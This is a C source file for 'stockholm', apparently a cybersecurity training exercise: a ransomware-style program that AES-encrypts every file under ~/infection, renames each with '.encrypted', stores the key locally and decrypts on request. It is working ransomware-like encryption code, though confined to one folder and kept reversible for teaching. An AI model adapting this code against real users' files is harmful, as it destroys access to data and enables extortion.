#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <dirent.h>
#include <sys/stat.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <time.h>
#include <openssl/evp.h>
#include <openssl/rand.h>
#include <openssl/err.h>

#define VERSION "1.0"
#define INFECTION_DIR "infection"
#define KEY_SIZE 32
#define IV_SIZE 16
#define BLOCK_SIZE 16

// Global variables
unsigned char encryption_key[KEY_SIZE];
unsigned char encryption_iv[IV_SIZE];
int silent_mode = 0;
int reverse_mode = 0;
char *provided_key = NULL;

void print_help() {
    printf("Usage: stockholm [OPTIONS]\n");
    printf("Options:\n");
    printf("  -h, --help      Display this help message\n");
    printf("  -v, --version   Display the version of the program\n");
    printf("  -r, --reverse   Reverse the infection using the provided key\n");
    printf("  -s, --silent    Run in silent mode (no output)\n");
    printf("\nThe program works in the ~/infection directory only.\n");
}

void print_version() {
    printf("stockholm version %s\n", VERSION);
    #ifdef __APPLE__
        printf("Built for macOS\n");
    #endif
    printf("Created by Cybersecurity Piscine\n");
}

// AES encryption/decryption using EVP (OpenSSL)
int aes_encrypt_decrypt(unsigned char *data, size_t *data_len, 
                        unsigned char *key, unsigned char *iv, int encrypt) {
    EVP_CIPHER_CTX *ctx = EVP_CIPHER_CTX_new();
    if(!ctx) {
        return 0;
    }

    if(encrypt) {
        if(EVP_EncryptInit_ex(ctx, EVP_aes_256_cbc(), NULL, key, iv) != 1) {
            EVP_CIPHER_CTX_free(ctx);
            return 0;
        }
    } else {
        if(EVP_DecryptInit_ex(ctx, EVP_aes_256_cbc(), NULL, key, iv) != 1) {
            EVP_CIPHER_CTX_free(ctx);
            return 0;
        }
    }

    unsigned char *out_buf = malloc(*data_len + BLOCK_SIZE);
    if(!out_buf) {
        EVP_CIPHER_CTX_free(ctx);
        return 0;
    }

    int out_len = 0;
    int total_len = 0;

    if(encrypt) {
        if(EVP_EncryptUpdate(ctx, out_buf, &out_len, data, *data_len) != 1) {
            free(out_buf);
            EVP_CIPHER_CTX_free(ctx);
            return 0;
        }
    } else {
        if(EVP_DecryptUpdate(ctx, out_buf, &out_len, data, *data_len) != 1) {
            free(out_buf);
            EVP_CIPHER_CTX_free(ctx);
            return 0;
        }
    }
    total_len = out_len;

    if(encrypt) {
        if(EVP_EncryptFinal_ex(ctx, out_buf + total_len, &out_len) != 1) {
            free(out_buf);
            EVP_CIPHER_CTX_free(ctx);
            return 0;
        }
    } else {
        if(EVP_DecryptFinal_ex(ctx, out_buf + total_len, &out_len) != 1) {
            free(out_buf);
            EVP_CIPHER_CTX_free(ctx);
            return 0;
        }
    }
    total_len += out_len;

    memcpy(data, out_buf, total_len);
    *data_len = total_len;

    free(out_buf);
    EVP_CIPHER_CTX_free(ctx);
    return 1;
}

void generate_key_iv() {
    if(RAND_bytes(encryption_key, KEY_SIZE) != 1) {
        fprintf(stderr, "Error: Failed to generate random key\n");
        exit(EXIT_FAILURE);
    }
    if(RAND_bytes(encryption_iv, IV_SIZE) != 1) {
        fprintf(stderr, "Error: Failed to generate random IV\n");
        exit(EXIT_FAILURE);
    }
}

void save_key_iv(const char *filename) {
    FILE *fp = fopen(filename, "wb");
    if(!fp) {
        if(!silent_mode) perror("Error opening key file");
        return;
    }
    fwrite(encryption_key, 1, KEY_SIZE, fp);
    fwrite(encryption_iv, 1, IV_SIZE, fp);
    fclose(fp);
}

int load_key_iv(const char *filename) {
    FILE *fp = fopen(filename, "rb");
    if(!fp) return 0;
    size_t read_size = fread(encryption_key, 1, KEY_SIZE, fp);
    if(read_size != KEY_SIZE) {
        fclose(fp);
        return 0;
    }
    read_size = fread(encryption_iv, 1, IV_SIZE, fp);
    fclose(fp);
    return (read_size == IV_SIZE);
}

void key_to_hex(unsigned char *key, size_t size, char *hex_str) {
    for(size_t i = 0; i < size; i++) {
        sprintf(hex_str + (i * 2), "%02x", key[i]);
    }
    hex_str[size * 2] = '\0';
}

int hex_to_key(const char *hex_str, unsigned char *key, size_t size) {
    size_t len = strlen(hex_str);
    if(len != size * 2) return 0;
    for(size_t i = 0; i < size; i++) {
        if(sscanf(hex_str + (i * 2), "%02hhx", &key[i]) != 1) return 0;
    }
    return 1;
}

void process_file(const char *path, int encrypt) {
    FILE *fp = fopen(path, "rb+");
    if(!fp) {
        if(!silent_mode) perror("Error opening file");
        return;
    }

    fseek(fp, 0, SEEK_END);
    long file_size = ftell(fp);
    fseek(fp, 0, SEEK_SET);

    if(file_size <= 0) {
        fclose(fp);
        return;
    }

    unsigned char *content = malloc(file_size + BLOCK_SIZE);
    if(!content) {
        fclose(fp);
        return;
    }

    size_t bytes_read = fread(content, 1, file_size, fp);
    if(bytes_read != (size_t)file_size) {
        free(content);
        fclose(fp);
        return;
    }

    size_t data_len = file_size;
    
    if(encrypt) {
        unsigned char iv[IV_SIZE];
        if(RAND_bytes(iv, IV_SIZE) != 1) {
            free(content);
            fclose(fp);
            return;
        }
        
        if(!aes_encrypt_decrypt(content, &data_len, encryption_key, iv, 1)) {
            free(content);
            fclose(fp);
            return;
        }
        
        unsigned char *encrypted_data = malloc(data_len + IV_SIZE);
        if(!encrypted_data) {
            free(content);
            fclose(fp);
            return;
        }
        
        memcpy(encrypted_data, iv, IV_SIZE);
        memcpy(encrypted_data + IV_SIZE, content, data_len);
        data_len += IV_SIZE;
        
        fseek(fp, 0, SEEK_SET);
        fwrite(encrypted_data, 1, data_len, fp);
        ftruncate(fileno(fp), data_len);
        
        free(encrypted_data);
        free(content);
    } else {
        if(file_size < IV_SIZE) {
            free(content);
            fclose(fp);
            return;
        }
        
        unsigned char iv[IV_SIZE];
        memcpy(iv, content, IV_SIZE);
        data_len -= IV_SIZE;
        memmove(content, content + IV_SIZE, data_len);
        
        if(!aes_encrypt_decrypt(content, &data_len, encryption_key, iv, 0)) {
            free(content);
            fclose(fp);
            return;
        }
        
        fseek(fp, 0, SEEK_SET);
        fwrite(content, 1, data_len, fp);
        ftruncate(fileno(fp), data_len);
        
        free(content);
    }
    
    fclose(fp);
}

int is_encrypted(const char *path) {
    const char *ext = strrchr(path, '.');
    if(ext && strcmp(ext, ".encrypted") == 0) return 1;
    return 0;
}

void process_directory(const char *path, int encrypt) {
    DIR *dir = opendir(path);
    if(!dir) {
        if(!silent_mode) fprintf(stderr, "Error: Cannot open directory %s\n", path);
        return;
    }

    struct dirent *entry;
    while((entry = readdir(dir)) != NULL) {
        if(strcmp(entry->d_name, ".") == 0 || strcmp(entry->d_name, "..") == 0) {
            continue;
        }

        char fullpath[1024];
        snprintf(fullpath, sizeof(fullpath), "%s/%s", path, entry->d_name);

        struct stat st;
        if(stat(fullpath, &st) == -1) continue;

        if(S_ISDIR(st.st_mode)) {
            process_directory(fullpath, encrypt);
        } else if(S_ISREG(st.st_mode)) {
            if(strstr(fullpath, ".key") != NULL) continue;

            if(encrypt) {
                if(is_encrypted(fullpath)) {
                    if(!silent_mode) printf("File already encrypted: %s\n", fullpath);
                    continue;
                }

                process_file(fullpath, 1);

                char newpath[1024];
                snprintf(newpath, sizeof(newpath), "%s.encrypted", fullpath);
                rename(fullpath, newpath);

                if(!silent_mode) printf("Encrypted: %s\n", fullpath);
            } else {
                if(is_encrypted(fullpath)) {
                    char original_path[1024];
                    strcpy(original_path, fullpath);
                    char *ext = strstr(original_path, ".encrypted");
                    if(ext) *ext = '\0';

                    process_file(fullpath, 0);
                    rename(fullpath, original_path);

                    if(!silent_mode) printf("Decrypted: %s\n", original_path);
                }
            }
        }
    }
    closedir(dir);
}

void get_infection_path(char *path, size_t size) {
    const char *home = getenv("HOME");
    if(!home) {
        fprintf(stderr, "Error: HOME environment variable not set\n");
        exit(EXIT_FAILURE);
    }
    snprintf(path, size, "%s/%s", home, INFECTION_DIR);
}

int ensure_infection_dir(const char *path) {
    struct stat st;
    if(stat(path, &st) == 0) {
        return S_ISDIR(st.st_mode);
    }
    return (mkdir(path, 0755) == 0);
}

int main(int ac, char **av) {
    for(int i = 1; i < ac; i++) {
        char *ptr = av[i];
        if(strcmp(ptr, "-h") == 0 || strcmp(ptr, "--help") == 0) {
            print_help();
            return 0;
        } else if(strcmp(ptr, "-v") == 0 || strcmp(ptr, "--version") == 0) {
            print_version();
            return 0;
        } else if(strcmp(ptr, "-r") == 0 || strcmp(ptr, "--reverse") == 0) {
            if(i + 1 < ac) {
                provided_key = av[++i];
                reverse_mode = 1;
            } else {
                fprintf(stderr, "Error: -r/--reverse requires a key argument\n");
                return 1;
            }
        } else if(strcmp(ptr, "-s") == 0 || strcmp(ptr, "--silent") == 0) {
            silent_mode = 1;
        }
    }

    char infection_path[1024];
    get_infection_path(infection_path, sizeof(infection_path));

    if(!ensure_infection_dir(infection_path)) {
        fprintf(stderr, "Error: Failed to create/access infection directory\n");
        return 1;
    }

    char key_path[1024];
    snprintf(key_path, sizeof(key_path), "%s/.key", infection_path);

    if(reverse_mode) {
        if(!load_key_iv(key_path)) {
            fprintf(stderr, "Error: Key file not found or invalid\n");
            return 1;
        }

        char key_string[KEY_SIZE * 2 + 1];
        key_to_hex(encryption_key, KEY_SIZE, key_string);

        if(strcmp(key_string, provided_key) != 0) {
            fprintf(stderr, "Error: Invalid key\n");
            return 1;
        }

        process_directory(infection_path, 0);
        unlink(key_path);

        if(!silent_mode) {
            printf("Decryption completed successfully\n");
        }
    } else {
        generate_key_iv();
        save_key_iv(key_path);

        char key_string[KEY_SIZE * 2 + 1];
        key_to_hex(encryption_key, KEY_SIZE, key_string);

        process_directory(infection_path, 1);

        if(!silent_mode) {
            printf("\nEncryption completed successfully.\n");
            printf("KEY: %s\n", key_string);
            printf("WARNING: Keep this key safe! To decrypt: stockholm -r [key]\n");
        }
    }

    return 0;
}